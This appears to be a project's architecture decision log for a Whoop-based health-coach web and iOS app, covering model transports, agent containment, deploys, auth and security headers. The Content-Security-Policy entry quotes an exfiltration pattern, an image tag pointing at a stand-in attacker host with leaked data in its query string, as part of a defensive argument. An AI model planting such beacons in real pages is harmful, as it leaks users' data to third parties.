## 2026-08-18: Coach uses native provider transports behind one runtime contract

**Decision:** Keep Coach authentication, streaming, work logs, and persistence behind a provider-neutral runner, while each provider uses its strongest native transport. Cursor moves to persistent `cursor-agent acp` sessions, and the authenticated ACP runtime becomes authoritative for both model discovery and execution; Anthropic keeps its existing SDK loop. The private Whoop MCP server remains the contained tool bridge and resets its write guards through a server-controlled epoch on every turn.

**Rationale:** Thread 150 accepted GPT-5.6 Luna from Cursor's account API but the separately spawned print-mode CLI rejected the bracket-encoded selection before its first event. One authoritative runtime removes that split-brain catalog, while a common internal contract avoids forcing Anthropic or future Codex integrations through ACP when their native SDK or app-server transport is a better fit. ACP session persistence also removes per-turn agent startup without widening Cursor's filesystem, shell, or web permissions.

**Status:** active

**References:** #537, `apps/web/src/lib/coach/provider-runner.ts`, `apps/web/src/lib/coach/cursor-acp-runtime.ts`, `apps/web/src/lib/coach/cursor-acp-registry.ts`, `apps/web/src/coach-mcp/turn-state.ts`

---

## 2026-08-18: Coach runs Cursor through per-user ACP sessions

**Decision:** Production uses `COACH_CURSOR_TRANSPORT=acp` for Cursor model discovery and Coach turns. Each runtime receives the server-resolved per-user BYOK credential non-interactively, keeps session state isolated by user, thread, credential, and prompt fingerprints, and connects only the product-owned Whoop MCP server. Cursor Agent 2026.08's metadata-redacted `MCP: tool` notifications are tracked as `whoop_tool` for live activity, audit counts, and the tool-call cap without fabricating an exact tool name in conversation history.

**Rationale:** The live production canary returned 35 account-authorized models, and an end-to-end GPT-5.6 Luna turn resolved Luna and completed two Whoop MCP calls. The deprecated one-shot CLI path caused model-selection drift and provider refusals; machine-global interactive Cursor login would also violate BYOK isolation. Treating the generic MCP notification as invisible would make successful calls disappear from the UI and logs and bypass the 12-call safety cap.

**Status:** active

**References:** #537, PR #543, PR #546, PR #547, `apps/web/src/lib/coach/cursor-acp-runtime.ts`, `apps/web/src/lib/coach/cursor-acp-turn.ts`, `docs/operations/environment-and-deploy.md`

---

## 2026-08-18: Coach model choice does not remove core tools

**Decision:** Every selectable Coach model receives the same product-owned tool surface, including guarded Whoop sync. Cursor-backed models expose `trigger_whoop_sync` through the existing per-turn MCP server; the shared `executeTool` path continues to enforce tenant scoping, the one-sync-per-turn cap, and the sync cooldown.

**Rationale:** Model selection is a quality and latency choice, not a capability mode. Omitting sync only from Cursor-backed models caused a selected GPT model to tell the user that sync was unavailable even though the Coach product and system prompt promised it.

**Status:** active

**References:** `apps/web/src/coach-mcp/tool-policy.ts`, `apps/web/src/coach-mcp/server.ts`, `apps/web/src/lib/coach/tools.ts`

---

## 2026-08-18: Model selection uses one compact searchable panel

**Decision:** Keep model search, selection, and model-specific reasoning controls inside a single compact picker. Model rows use a conventional right-facing drill-in affordance, reasoning replaces the list within the same panel, and a left-facing back control returns to the filtered model list.

**Rationale:** The prior desktop interaction opened a second panel to the left while leaving the parent list visible on the right, reversing normal navigation direction and consuming excessive space. A single-panel flow preserves context and scales better as the live Cursor catalog grows.

**Status:** active

**References:** `apps/web/src/components/coach/CoachModelPicker.tsx`, `apps/web/src/app/globals.css`

---

## 2026-08-17: Refresh-only keepalive authenticates via fail-closed shared-secret bearer, exempted by exact path

**Decision:** `POST /api/whoop/refresh` (#273) force-refreshes every active (not already `needs_reauth`) user's Whoop token via the existing `getValidAccessToken(userId, true)` path on a 30-minute systemd timer, and is gated by a shared-secret `Authorization: Bearer <secret>` compared with `crypto.timingSafeEqual` (length-guarded so mismatched lengths can't throw). The secret lives in `WHOOP_REFRESH_SECRET`; when unset or empty the route returns 404 and does nothing. This fails closed the same way the `ADMIN_APPLE_SUB` admin gate does (unconfigured → no access), but the concrete HTTP shape is deliberately different, not copied: `ADMIN_APPLE_SUB` requires a signed-in session first, then returns 500 (unconfigured) or 403 (wrong admin); this route has no session at all — a systemd timer holds only the bearer secret — so it returns 404 when the secret is unconfigured and 401 for a missing/wrong bearer against a configured secret. The exact path `/api/whoop/refresh` (not a broader `/api/whoop/` prefix, which would also expose the webhook-adjacent surface) is added to `AUTH_EXEMPT_PREFIXES` in `apps/web/src/proxy.ts` so the timer can reach it without a session cookie. No loopback/source-IP check was added. A run with any per-user failure (or nothing active to refresh) returns HTTP 502, not 200, so `curl --fail` — and therefore the systemd unit — actually fails when the keepalive isn't doing its job; each attempt also writes a `sync_logs` row (`source = "keepalive"`) so a failure is visible on `/logs`, not just in journald. The systemd unit reads the bearer value from a `root:george`-owned, mode-640 header file via `curl -H @file`, never from an expanded `${VAR}` in `ExecStart` — the latter lands the secret in the process's argv, which is readable via `/proc/<pid>/cmdline` for the life of the call. Mode 640 (not 600) is deliberate: the unit runs as `User=george`, not root, so the file has to stay group-readable by that account or every invocation fails closed forever with no signal beyond a failed systemd unit — root-only ownership was an internal inconsistency caught in review and corrected before merge.

**Rationale:** 30 minutes gives 4x margin under Whoop's observed ~3h idle refresh-token TTL (48 calls/day) versus 60 minutes' 2x margin, which lets a single missed tick (box asleep, deploy restart, timer skew) put the next attempt past the TTL — decided in the #263 audit comment (2026-08-17) that resolved this issue's two open decisions. A bearer secret was chosen over HMAC because it buys nothing extra for a caller running on the same box as the app. Widening `AUTH_EXEMPT_PREFIXES` is a real cost — CLAUDE.md requires this log entry for it — so the route is designed to fail closed and to leak nothing (no tokens, no secrets, response bodies carry only user ids and ok/failed counts). A loopback/source-IP check was deliberately rejected: every request arrives via the shared `cloudflared` tunnel and therefore already looks loopback at the app layer, so such a check would be security theatre, not a real second factor — the bearer secret is the only actual gate.

**Status:** active

**References:** #273, #263 (audit + decision comments, 2026-08-16/17), #521, `apps/web/src/app/api/whoop/refresh/route.ts`, `apps/web/src/proxy.ts`, `apps/web/src/lib/whoop/token.ts`, `systemd/whoop-web-refresh.service`, `systemd/whoop-web-refresh.timer`, `docs/operations/environment-and-deploy.md` (install procedure)

---

## 2026-08-17: Beautiful UI augments Coach's live states

**Decision:** Adapt Beautiful UI's Thinking, Tool Chips/Task Rows, Streaming Text, and Chat/Prompt Bar interaction grammar onto Coach's existing work log, tool activity, answer stream, and composer. Do not copy demo timelines or expose provider-private chain-of-thought; the trace may show only already-visible commentary, operational phase labels, and bounded tool input/output. Components without a matching live Coach state remain out of scope.

**Rationale:** Coach already owns the underlying SSE, persistence, accessibility, attachments, model controls, and Quiet Instrument layout. Binding visual upgrades to those real contracts improves feedback without creating a second chat architecture, fake progress, hard-coded demo data, or a hidden-reasoning disclosure risk.

**Status:** active

**References:** `apps/web/src/components/coach/CoachWorkDisclosure.tsx`, `apps/web/src/components/coach/CoachToolCall.tsx`, `apps/web/src/components/coach/MessageBubble.tsx`, `apps/web/src/components/coach/ChatInput.tsx`, Beautiful UI component brief artifact `art_20260817T193243Z_efeaf3104f`

---

## 2026-08-16: CSP ships report-only, and its violations are collected authenticated

**Decision:** Split the app's Content-Security-Policy in two. A small enforcing header (`frame-ancestors 'none'`, `object-src 'none'`, `base-uri 'self'`, `form-action 'self'`, plus `upgrade-insecure-requests` in production) ships immediately from `next.config.ts` alongside `X-Content-Type-Options`, `X-Frame-Options`, `Referrer-Policy`, `Permissions-Policy` and HSTS. The full candidate policy — `default-src 'self'`, nonce-based `script-src 'self'`, `img-src 'self' data: blob:` — ships as `Content-Security-Policy-Report-Only` from `src/proxy.ts`, which is the only place a per-request nonce can be minted. Violations are collected from the `securitypolicyviolation` DOM event and forwarded through the existing authenticated `/api/log/client`, land in `client_logs`, and render on `/logs` under a "Client events" card (`recentClientLogs` in `apps/web/src/lib/db/client-logs.ts`, previously written but never read — added as part of the same PR). No `report-uri`/`report-to` endpoint is added, and `AUTH_EXEMPT_PREFIXES` is unchanged. Flipping the candidate policy to enforcing is a separate, later change that must be justified by the collected reports — with the coverage limits below taken into account, not just an empty-looking report window.

**Rationale:** A CSP that breaks the app is worse than no CSP, and this repo deploys straight to a single live box with no staging tier — so the directives that can block a resource are measured before they are enforced. `object-src`, `base-uri`, and `form-action` are still enforced immediately despite `object-src` and `form-action` being genuine CSP *fetch*/action directives capable of blocking a resource (an `<object>`/`<embed>` load, a form submission) — they get no grace period not because they're incapable of blocking something, but because each was individually audited against this codebase: no `<object>`/`<embed>`/`<applet>` anywhere, and DOMPurify's default allowlist excludes both tags; the only `<form>` (`settings/page.tsx`) posts same-origin to `/api/auth/logout`, `/signin` uses a plain link, and Apple's `form_post` callback is governed by Apple's own CSP. `frame-ancestors` and `base-uri` are the only directives here that are not fetch directives at all. A standards `report-uri` collector would have to accept unauthenticated POSTs, because browsers strip credentials from violation reports; that means widening the auth-exempt surface and putting an abusable write endpoint on the public internet, to buy report coverage that a single-user dashboard gets from the DOM event for free. `img-src` is the directive that actually matters here: DOMPurify preserves `<img src="https://attacker/?leak=...">`, so the stored-XSS class from #492 can still exfiltrate through an image beacon with scripts fully blocked.

**Report coverage limits (read before flipping to enforcing):** the `securitypolicyviolation` listener attaches post-hydration and misses early-load violations; `/api/log/client`'s 10/s per-user rate limit silently drops the remainder of a violation burst; `CSP_REPORTS_PER_PAGE = 20` in `ClientLogBootstrap` is enforced per **layout mount**, not per page load, so a long-lived SPA session under-reports; only Chromium was driven during verification (Safari/iOS WKWebView unverified); and any inline script Cloudflare injects in front of the app (challenge pages, email obfuscation, RUM) never reaches this collector and could break outright at flip time. Full detail in the "Report coverage limits" doc comment atop `apps/web/src/lib/security-headers.ts`.

**Status:** active

**References:** #501, #492, `apps/web/src/lib/security-headers.ts`, `apps/web/src/proxy.ts`, `apps/web/next.config.ts`, `apps/web/src/components/ClientLogBootstrap.tsx`, `apps/web/src/app/(dashboard)/logs/page.tsx`

---

## 2026-08-16: Split-brain user merge resolves conflicts survivor-wins

**Decision:** `mergeUserInto` merges every table that carries a `user_id`, using one of two strategies. Surrogate-keyed tables (`USER_FK_TABLES`) get a bare `UPDATE ... SET user_id`. The seven tables where `user_id` sits in a PRIMARY KEY or UNIQUE index (`USER_FK_CONFLICT_TABLES`: `recovery`, `cycles`, `daily_summary`, `sleep`, `integrations`, `user_settings`, `device_tokens`) are merged **survivor wins** — non-colliding loser rows are repointed, colliding loser rows are deleted, and the per-table drop count is logged on the merge line at warn level. Both strategies run inside the existing merge transaction. `KNOWN_UNMERGED_USER_FK_TABLES` must stay empty; a table left unmerged is not a safe parking spot.

**Rationale:** Survivor-wins is deterministic, never mutates data belonging to the account that is staying, and in practice both rows derive from the same Whoop account so they are near-identical. Excluding the conflicting tables did not dodge the conflict question — it converted a UNIQUE collision into a `FOREIGN KEY constraint failed` on the trailing `DELETE FROM users`, taking Sign in with Apple down (and, for `chat_attachments`' `ON DELETE CASCADE`, silently destroying data) instead of losing one duplicate row.

**Status:** active

**References:** #504, #502, `apps/web/src/lib/db/auth.ts`, `apps/web/src/lib/db/connection.test.ts`

---

## 2026-08-11: Production deploys gate on the contained Cursor launcher

**Decision:** Install Cursor Agent at the standardized runtime path `/home/george/.local/bin/cursor-agent` and make `scripts/deploy` run a launcher canary before build or restart. The canary executes `--version` with the same manifest-backed minimal PATH used by Coach, and `scripts/deploy --check` reports the same readiness signal.

**Rationale:** The Oracle-to-Optiplex migration copied `COACH_CURSOR_AGENT_BIN` but not the executable, so every Cursor turn failed immediately with `ENOENT` while the web health check stayed green. Testing only the HTTP process cannot detect a missing optional subprocess or a self-update that adds an unavailable launcher dependency; a pre-restart canary catches both while leaving the currently running release untouched.

**Status:** active

**References:** #467, `scripts/check-cursor-agent.mjs`, `scripts/deploy`, `apps/web/src/lib/coach/cursor-launcher-tools.json`, `docs/operations/environment-and-deploy.md`

---

## 2026-08-07: Simulator debug sessions mint on opti through Fleet

**Decision:** Debug simulator launches mint the existing 30-day user JWT on Fleet node `opti`, reading `JWT_SIGNING_KEY` only from the protected production environment and returning only the signed token to the launcher. The launcher validates that token against the production API and injects it only through Debug-only `COACH_DEBUG_TOKEN`; Release builds continue to require Sign in with Apple. Do not add a public dev-auth endpoint, embed credentials, or print the signing key/token.

**Rationale:** Browser-mirrored simulators cannot reliably control Apple’s secure authorization sheet, but developer bypass must remain behind trusted operator access. Fleet replaces retired VM/Tailscale SSH while preserving the same server-side secret boundary and production authorization semantics.

**Status:** active

**References:** `apps/ios/scripts/run-dev-simulator.sh`, `apps/ios/Sources/CoachApp.swift`, `apps/ios/Sources/APIClient.swift`

---

## 2026-08-07: Production runtime and canonical data move to opti

**Decision:** Retire the Oracle `whoop-vm` and run the production web/API process, Cursor agent, canonical SQLite database, backups, secrets, and builds on Fleet node `opti`. Use user-level systemd with the pinned NVM Node 20.20.2 runtime, publish both hostnames through an outbound Cloudflare Tunnel, keep GitHub Actions CI-only, and make `scripts/deploy` the only release path. The Oracle instance must remain recoverable until its live database and environment have been migrated and verified on `opti`.

**Rationale:** The small Oracle instance repeatedly exhausted memory during dependency installation and builds, while splitting build, runtime, data, and rollback across two hosts increased ABI and operational failure modes. `opti` has sufficient capacity, stable Fleet access, and can keep the native build and runtime ABI identical; Cloudflare Tunnel provides public ingress without opening the home network.

**Status:** active

**References:** `scripts/deploy`, `systemd/whoop-web.service`, `systemd/whoop-cloudflared.service`, `docs/operations/environment-and-deploy.md`

---

## 2026-08-07: Production builds move from the runtime VM to the Optiplex fleet node

**Decision:** Run production dependency installation and Next.js compilation in an isolated worktree on Fleet node `opti`, inside the pinned `node:20-bullseye` Podman image. `whoop-vm` becomes artifact-only: it retains runtime secrets and the canonical SQLite database, verifies and stages the checksummed runtime archive, switches release paths during a brief service stop, restarts, and verifies the exact build SHA. GitHub Actions remains CI-only; an operator invokes the canonical `scripts/deploy` after verification.

**Rationale:** Two consecutive on-VM installs/builds exhausted the Oracle instance's 1 GB memory and swap, making both SSH and production HTTP unavailable. The Optiplex has compatible x86_64 Linux, 8 GB RAM, and a Fleet-managed access path; pinning Node 20 on Debian Bullseye also keeps native modules compatible with the production Node ABI and older glibc while preventing application secrets from leaving the VM.

**Status:** superseded by 2026-08-07 production runtime and canonical data move to opti

**References:** `scripts/deploy`, `.github/workflows/ci.yml`, `docs/operations/environment-and-deploy.md`

---

## 2026-08-07: Quiet Instrument constrains every web route through four layers

**Decision:** Rebuild the web UI around a four-layer contract: closed tokens, twelve enum-only primitives, an intent router with per-route hierarchy, and machine-enforced lint rules. Interaction uses foreground/background contrast rather than an `--accent` token; hue is reserved for brand identity, metric identity, and semantic state. Every migrated route gets exactly one hero metric, at most six quiet metrics, at most two charts above the fold, and zero resting bordered containers except genuinely tappable or elevated surfaces.

**Rationale:** The current surface drift comes from several simultaneously legal styling systems and undifferentiated information density, not from missing visual polish. A closed vocabulary plus numeric route budgets preserves all existing product behavior while making the quieter near-monochrome direction deterministic for future contributors and agents.

**Status:** active

**References:** `apps/web/src/styles/tokens.css`, `apps/web/src/components/primitives/`, Open Design `design-system-v2.html`, Open Design `design-system.html`, PR #481

---

## 2026-08-07: Simulator auth bypass stays behind trusted VM access

**Decision:** Debug simulator launches may bypass Sign in with Apple by minting a normal 30-day user session inside `whoop-vm` over Tailscale SSH and injecting it through `COACH_DEBUG_TOKEN`. The launcher validates the session before installation and suppresses secure system permission prompts for that Debug process; Release builds retain Apple authentication and the normal HealthKit and notification flow. Do not add a public development-auth endpoint or embed credentials in the app or repository.

**Rationale:** Browser-mirrored simulators cannot reliably render or control Apple's secure authorization sheets, but they still need valid production credentials to show the same data and threads as web. Reusing the existing JWT verifier behind authenticated Tailnet and sudo access provides the required developer convenience without creating an internet-facing backdoor or weakening production request authorization.

**Status:** superseded by 2026-08-07 simulator debug sessions mint on opti through Fleet

**References:** `apps/ios/scripts/run-dev-simulator.sh`, `apps/ios/Sources/CoachApp.swift`, `apps/ios/Sources/APIClient.swift`

---

## 2026-08-07: Boolean Cursor reasoning uses on/off switches

**Decision:** When Cursor exposes a reasoning parameter whose only values are `true` and `false`, web and iOS present one native-style Reasoning switch and label its state `Reasoning on` or `Reasoning off`. Continue persisting and forwarding Cursor's raw boolean tokens unchanged; non-boolean reasoning parameters retain their catalog-backed discrete choices.

**Rationale:** Raw protocol values are correct for validation and CLI execution but are implementation details, not useful model-picker copy. A boolean switch communicates the actual choice consistently across clients without inventing a lossy mapping for models that expose effort levels instead.

**Status:** active

**References:** `apps/web/src/components/coach/CoachModelPicker.tsx`, `apps/web/src/lib/coach/cursor-model-params.ts`, `apps/ios/Sources/CoachModelPicker.swift`, `apps/ios/Sources/CoachModelSelection.swift`

---

## 2026-08-07: Cursor reasoning follows the live model-parameter catalog

**Decision:** Preserve Cursor model `parameters` and `variants` from the account-scoped catalog, persist validated raw parameter selections per user and model, and pass them through the contained CLI using Cursor's bracket model syntax. Web and iOS expose a reasoning submenu only when that model advertises a controllable thinking, reasoning, effort, or thought-level parameter; fixed and unsupported models do not receive a synthetic control. Keep the direct HTTP catalog and `cursor-agent --mode ask` execution boundary instead of adding the Node 22-only SDK runtime.

**Rationale:** Cursor models do not share one universal effort enum: the catalog supplies each account's allowed parameter IDs, values, variants, and defaults, while the current CLI accepts parameterized selections such as `gpt-5.5[effort=high]`. Persisting raw validated values avoids lossy mappings between `max`, `xhigh`, `extra-high`, boolean thinking, and fixed-effort models while preserving the production Node 20 and MCP-containment constraints.

**Status:** superseded by 2026-08-18 Coach native provider transports decision

**References:** `apps/web/src/lib/coach/cursor-model-params.ts`, `apps/web/src/lib/coach/cursor-models.ts`, `apps/web/src/lib/coach/cursor-loop.ts`, `apps/ios/Sources/CoachModelSelection.swift`

---

## 2026-08-07: Model-picker follow-up is UI parity, not a selection-flow refactor

**Decision:** Keep the existing model-first selection behavior and supported `None`, `Low`, `Medium`, `High`, and `Max` reasoning values unchanged. Limit the follow-up to model-list cleanup, responsive web positioning/scroll/focus accessibility, and an equivalent native iOS composer control backed by the existing settings and Cursor-catalog endpoints; file any larger flow redesign separately.

**Rationale:** The intended interaction is the existing Cursor-inspired selector with its hierarchy inverted, and the reported problems are presentation and accessibility defects. Sharing the current server preferences across web and iOS delivers cross-client parity without reopening provider behavior, chat sending, or navigation architecture.

**Status:** superseded by 2026-08-07 Cursor parameter decision

**References:** `apps/web/src/components/coach/CoachModelPicker.tsx`, `apps/ios/Sources/CoachModelPicker.swift`, `apps/ios/Sources/CoachModelSelection.swift`

---

## 2026-08-06: Coach supports next-draft composition and explicit thinking off

**Decision:** Keep the Coach textarea editable while a turn is active, but allow only one in-flight turn and keep attachments, model changes, and Send disabled until it finishes. Clear submitted text immediately, preserve any follow-up draft through success or failure, and make the picker model-first: the primary panel lists models and a per-model submenu owns its supported customization. Anthropic adds a `None` reasoning setting that sends `thinking: { type: "disabled" }`; active levels continue to use adaptive thinking plus `output_config.effort`.

**Rationale:** Drafting the next question should not be coupled to model latency, while concurrent sends would abort or corrupt the active turn. A model-first hierarchy matches the selection task before revealing only settings that the chosen provider truly supports, and an explicit disabled state covers the no-thinking workflow without simulating “off” with a low effort value.

**Status:** active

**References:** `apps/web/src/components/coach/ChatInput.tsx`, `apps/web/src/components/coach/useChatSend.ts`, `apps/web/src/components/coach/CoachModelPicker.tsx`, `apps/web/src/lib/coach/loop.ts`

---

## 2026-08-06: Coach composer owns model and provider-supported effort controls

**Decision:** Keep the Coach model picker inside the message composer and align the compact trigger immediately before Send. Persist a per-user Coach effort preference; Anthropic Sonnet 4.6 exposes `low`, `medium`, `high`, and `max` through `output_config.effort`, while Cursor exposes only its live account-scoped model IDs because the production CLI has no documented independent effort flag.

**Rationale:** Model and effort are per-turn choices users need at composition time, and the Claude-style right-aligned placement keeps both controls in the action path. Provider-aware controls ensure every visible option changes the real request instead of presenting a cosmetic or unsupported Cursor setting.

**Status:** superseded by 2026-08-06 Coach next-draft and explicit thinking-off decision

**References:** PR #471, `apps/web/src/components/coach/CoachModelPicker.tsx`, `apps/web/src/lib/coach/loop.ts`, `apps/web/src/lib/db/user_settings.ts`

---

## 2026-07-30: Cursor LSP containment stays, implemented as an allowlist shim PATH

**Decision:** Keep #460's goal — Cursor must not resolve `npx`, so its optional ~119 MiB typescript-language-server never starts in the per-turn sandbox — but implement it as a per-turn `.shim-bin` directory inside the throwaway workspace, symlinking exactly the tools the cursor-agent bash launcher resolves via PATH (bash, env, basename, dirname, realpath, readlink), with the child PATH pointing only there. Never set the child PATH to empty, and never restore a system bin directory. `COACH_CURSOR_CHILD_PATH` remains the runtime escape hatch.

**Rationale:** #460 emptied PATH on the assumption that an absolute agent binary needs no PATH, but cursor-agent's entrypoint is a `#!/usr/bin/env bash` launcher script — the empty PATH failed its shebang and broke every production Cursor turn for ~2.5h (exit 127, thread 126). Restoring `/usr/bin` is not an option because `npx` lives there next to `bash`, which would resurrect the LSP on a 512M-capped service. An allowlist shim gives the launcher exactly what it needs and nothing more; spawn-env changes to this path must be smoke-tested against the real launcher, not mocked `spawn` (see PR #464, issue #467 for the auto-update canary).

**Status:** active

**References:** `apps/web/src/lib/coach/cursor-loop.ts` (`prepareCursorShimBin`, `cursorAgentChildPath`), PR #464, PR #460, issue #467

---

## 2026-07-30: CI verifies every web change and CD delegates to the production deploy script

**Decision:** Add GitHub Actions verification (`npm ci`, tests, build, and deploy-script syntax) for pull requests and `main`, then deploy verified `main` commits through a protected `production` environment using an ephemeral Tailscale workload identity. GitHub receives only the Tailscale federation client ID/audience; application runtime secrets remain in the VM's canonical `apps/web/.env.local`. The deploy job is serialized, opt-in through `PRODUCTION_DEPLOY_ENABLED`, and invokes `scripts/deploy --ref "$GITHUB_SHA"` as the single implementation of backup, build, restart, verification, and rollback reporting.

**Rationale:** CI should prove the exact commit before production changes, while deployment must preserve the hardened SQLite online-backup and health-verification behavior already encoded in `scripts/deploy`. Workload identity avoids a permanent runner or long-lived SSH/auth key, environment approval creates an explicit production boundary, and the enable flag lets the workflow merge safely before the one-time tailnet policy and federation credential are configured.

**Status:** superseded by 2026-08-07 production fleet-build decision

**References:** `.github/workflows/ci.yml`, `scripts/deploy`, `docs/operations/environment-and-deploy.md`

---

## 2026-07-30: Coach work receipts persist bounded visible operations

**Decision:** Persist a versioned, bounded JSON work receipt only on each new turn's final visible assistant message. Receipts contain user-visible pre-tool commentary plus redacted tool inputs, status, timing, row counts, errors, and bounded results. Do not reconstruct receipts from `chat_logs`, expose hidden model reasoning, send receipts back to the model, backfill historical turns, or attach receipts to intermediate tool rows.

**Rationale:** A final-message receipt gives the web client durable progressive disclosure across reloads without duplicating model context or treating operational logs as a reconstructable source of truth. Version validation, secret-key redaction, and the existing 12KB response-capture policy keep the client-safe payload explicit and bounded while preserving the exact tool history users need to inspect.

**Status:** active

**References:** `apps/web/src/lib/coach/work-log-types.ts`, `apps/web/src/lib/coach/work-log.ts`, `apps/web/src/lib/db/coach.ts`, `apps/web/src/components/coach/CoachWorkDisclosure.tsx`

---

## 2026-07-30: Coach image uploads are persistent, encrypted, and provider-complete

**Decision:** Coach accepts up to three image-only or captioned images per turn on web and iOS, encrypts normalized JPEG bytes in SQLite, retains them until thread deletion, and exposes at most the six newest images to model context. The feature does not ship until both Anthropic vision blocks and Cursor's contained per-turn MCP image tool pass live recognition; it never silently changes providers. Medical images receive visible observations, ranked possibilities with explicit uncertainty, red flags, follow-up questions, and clinician guidance, never a confirmed image-only diagnosis.

**Rationale:** Persistent cross-device threads require durable tenant-scoped storage, while encrypted BLOBs keep sensitive health/body images inside the existing canonical backup and vault boundary without public URLs or base64 in message JSON. Equal provider support avoids uploads behaving differently under a user's selected model, and the medical boundary preserves useful analysis without claiming reliability the vision providers do not offer for diagnosis or complex scans.

**Status:** active

**References:** issues #451, #452, #453, #454; `apps/web/src/lib/coach/`, `apps/web/src/lib/db/coach.ts`, `apps/ios/Sources/ChatView.swift`

---

## 2026-07-30: Cursor catalog uses the public HTTP endpoint on Node 20

**Decision:** Fetch each credential's account-scoped model catalog from Cursor's `GET /v1/models` endpoint with Bearer authentication, matching the official SDK's catalog request and response shape. Keep the existing contained `cursor-agent` subprocess loop for Coach execution and do not ship `@cursor/sdk` in the web runtime.

**Rationale:** A read-only production check found Node 20.20.2, while `@cursor/sdk` 1.0.26 requires Node 22.13 or newer and brings telemetry plus platform binary packages for a single catalog call. The direct authenticated request preserves live per-account model discovery without making this settings PR depend on a production Node upgrade.

**Status:** active; supersedes the SDK dependency decision below

**References:** issue #449, PR #450, `apps/web/src/lib/coach/cursor-models.ts`, `apps/web/package.json`

---

## 2026-07-30: Cursor SDK owns model discovery, not Coach execution

**Decision:** Add `@cursor/sdk` to the web app and use `Cursor.models.list({ apiKey })` for per-user credential validation and authenticated model discovery. Keep the existing contained `cursor-agent` subprocess loop for Coach execution; persist the selected canonical SDK model ID in the existing `cursor:<model>` preference and pass that ID to the CLI. Personal-key precedence and encrypted storage remain unchanged.

**Rationale:** The SDK returns a structured, account-scoped catalog (`id`, display name, description, aliases, parameters, and variants), while CLI model output is presentation text and can change shape. A full SDK runtime migration remains out of scope because the current CLI boundary and MCP permission controls are production-hardened; discovery alone is low-risk and eliminates a stale hard-coded model list.

**Status:** superseded by 2026-07-30 Cursor HTTP catalog decision

**References:** issue #449, PR #450, `apps/web/src/lib/coach/cursor-models.ts`, `apps/web/src/lib/coach/cursor-loop.ts`

---

## 2026-07-30: Cursor credentials follow per-user BYOK precedence

**Decision:** Add encrypted `cursor_key` + `cursor_key_version` columns to `user_settings`. Cursor key resolution now mirrors Anthropic: the authenticated user's decrypted key wins, `CURSOR_API_KEY` remains the shared server fallback, and no key means the provider is unavailable for that user. Settings exposes masked save/remove controls and validates new keys with the non-inference `cursor-agent models` command before persisting.

**Rationale:** The original Cursor provider in PR #416 deliberately supported only one operator-managed key, which made a revoked shared credential take every Cursor user offline and did not match the product's BYOK direction. Per-user encrypted keys isolate rotation and failures while retaining the existing server fallback for users who do not provide one.

**Status:** superseded by 2026-07-30 Cursor SDK model discovery decision (credential storage and precedence remain active)

**References:** PR #416 (shared-only decision superseded), issue #442, PR #450, `apps/web/src/lib/coach/cursor-key.ts`, `apps/web/src/lib/db/user_settings.ts`, `apps/web/src/app/api/me/cursor-key/route.ts`

---

## 2026-07-28: Deploys must be verified, not assumed — `/api/health` + `scripts/deploy`

**Decision:** A deploy is not "done" until the running process reports the commit that was deployed. Added an auth-exempt `/api/health` returning `{sha, built_at}` (stamped at build time by `next.config.ts`, overridable via `COACH_BUILD_SHA`), and `scripts/deploy`, which snapshots the DB, pulls, builds **detached**, restarts, and then fails loudly if `/api/health` does not report the target sha. `scripts/deploy --check` reports drift without changing anything. The prose deploy recipe in `CLAUDE.md` is demoted to a reference-only `<details>` block.

Also locked: `MAX_CURSOR_WALL_MS` (120s) is documented as a subprocess **reaper** coupled to the iOS `timeoutInterval = 130` — raising it without raising the client first converts a logged `chat_logs` error into an invisible client-side drop. Per-turn Cursor workspaces now unregister themselves from `~/.cursor/projects/`. Domain-table primary keys are documented per-table (`sleep` is `(user_id, sleep_id)`, `workouts` is `(id)`), not as a uniform `(user_id, date)`.

**Rationale:** Prod ran three commits behind `main` for a day while the merged fix for a live coach-timeout bug sat undeployed; nine of the last hundred coach turns were failing and the only signal was a user noticing blank messages. Every failure mode here was *invisible rather than hard*: no build identity, a build that survives a dropped ssh session and holds its lock, a `~/.cursor/projects` entry leaked per turn (123 accumulated on the agent box, 60 on prod), and a test suite red on `main` for 7 tests — which meant "tests pass" had stopped being a usable signal. Fixing the observability is what makes the next incident cheap; the timeout fix itself was already merged.

**Status:** active (the `MAX_CURSOR_WALL_MS` / iOS 130s coupling is superseded by the 2026-12-07 wall-cap decision)

**References:** `scripts/deploy`, `apps/web/src/app/api/health/route.ts`, `apps/web/src/lib/build-info.ts`, `apps/web/next.config.ts`, `apps/web/src/proxy.ts`, `apps/web/src/lib/coach/cursor-loop.ts`; supersedes the manual deploy recipe in `CLAUDE.md`; see also the 2026-07-26 Cursor latency decision.

---

## 2026-07-26: Cursor latency path prioritizes safe one-pass turns; warm SDK deferred

**Decision:** Optimize the production Coach around Cursor Composer 2.5 Fast while retaining the contained `cursor-agent --mode ask` process boundary. Add per-stage Cursor timing, use a compact Cursor-specific prompt, preload an authoritative SQLite daily snapshot for current/last-night intents so common questions finish in one model pass, immediately flush the SSE connection, send `done` as the terminal event, and recover dropped iOS streams by reconciling persisted messages. Legacy `cursor:composer-2.5` preferences resolve in memory to the Fast variant.

**Rationale:** Direct measurements separated the turn into ~1.3s fresh CLI initialization, remote inference, ~40ms SQLite tool execution, model/tool/model round trips, and a small process-close tail. Composer 2.5 Fast reduced direct raw model wall time, while preloading current context removed the much larger second inference pass for common health-status questions. Cursor's official SDK proved that a warm executor can eliminate almost all repeated initialization time, but its local runtime allowed shell execution in the safety probe, ignored the CLI containment configuration, and could not enable its built-in sandbox on this host. Adopting it now would expose app/health data to a broader tool surface, so it remains deferred until enforceable read-only containment is available. “Near zero” therefore means immediate accepted/query feedback plus removal of local and round-trip overhead, not zero remote inference.

**Status:** active — implementation and PR verification in progress

**References:** `apps/web/src/lib/coach/cursor-loop.ts`, `apps/web/src/lib/coach/prompts.ts`, `apps/web/src/lib/coach/provider.ts`, `apps/web/src/app/api/chat/route.ts`, `apps/ios/Sources/ChatService.swift`, `apps/ios/Sources/ChatView.swift`

---

## 2026-06-28: HealthKit workout enrichment + Stats surface shipped (issues #425–429; PRs #431, #433)

**Decision:** Brought the per-second intra-workout heart-rate stream — which Whoop's *developer API* does not expose but the Whoop *app* writes into Apple HealthKit — into the dashboard, plus a longitudinal Stats surface. Locked calls:
1. **HealthKit is a real data source, not just an HR bridge.** iOS `HealthKitService` (anchored backfill on first run + `HKObserverQuery` background delivery) posts to `POST /api/ingest/healthkit` (Bearer). New `workouts` columns `source` (`whoop`|`healthkit`), `hr_series` (downsampled JSON, ~1pt/5s, ≤600 pts), `external_id` (idempotency) via lazy ALTER.
